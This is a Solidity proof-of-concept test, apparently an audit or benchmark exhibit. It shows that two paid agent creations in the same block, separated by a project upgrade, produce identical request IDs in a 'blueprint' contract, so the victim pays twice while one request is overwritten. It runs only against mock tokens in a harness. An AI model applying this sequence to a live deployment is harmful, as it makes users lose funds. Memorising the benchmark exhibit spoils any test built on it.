// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L08_r1 is ExhibitHarness {
    address victim = vm.addr(0xA11CE);
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    uint256 cost = 100e18;

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1); // both creations must land in the same block
        _setup();

        _victim(victim);
        _attacker(address(this));
        _protocol(address(blueprint));

        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory proposal = "base64Proposal";
        string memory url1 = "https://server1.crestal.network";
        string memory url2 = "https://server2.crestal.network";

        // first paid agent creation
        vm.prank(victim);
        bytes32 req1 = blueprint.createAgentWithToken(pid, proposal, address(0), url1, address(mockToken));

        // same block: reset project state and create again with different serverURL
        vm.prank(victim);
        blueprint.upgradeProject(pid);
        vm.prank(victim);
        bytes32 req2 = blueprint.createAgentWithToken(pid, proposal, address(0), url2, address(mockToken));

        // index hardcoded to 0 and serverURL not in the requestID hash -> identical requestID
        assertTrue(req1 == req2, "requestIDs differ, no overwrite");

        // victim paid twice but only one deployment request exists
        uint256 paid = 1000e18 - mockToken.balanceOf(victim);
        assertEq(paid, 2 * cost, "victim not double-charged");
        assertEq(mockToken.balanceOf(feeWallet), 2 * cost, "fees not collected twice");

        // the first request's entry was overwritten: only one requestID is usable,
        // yet two payments were taken -> one payment is lost value
        (, , uint256 st) = blueprint.requestDeploymentStatus(req1);
        assertTrue(st != 0, "request does not exist");
    }
}
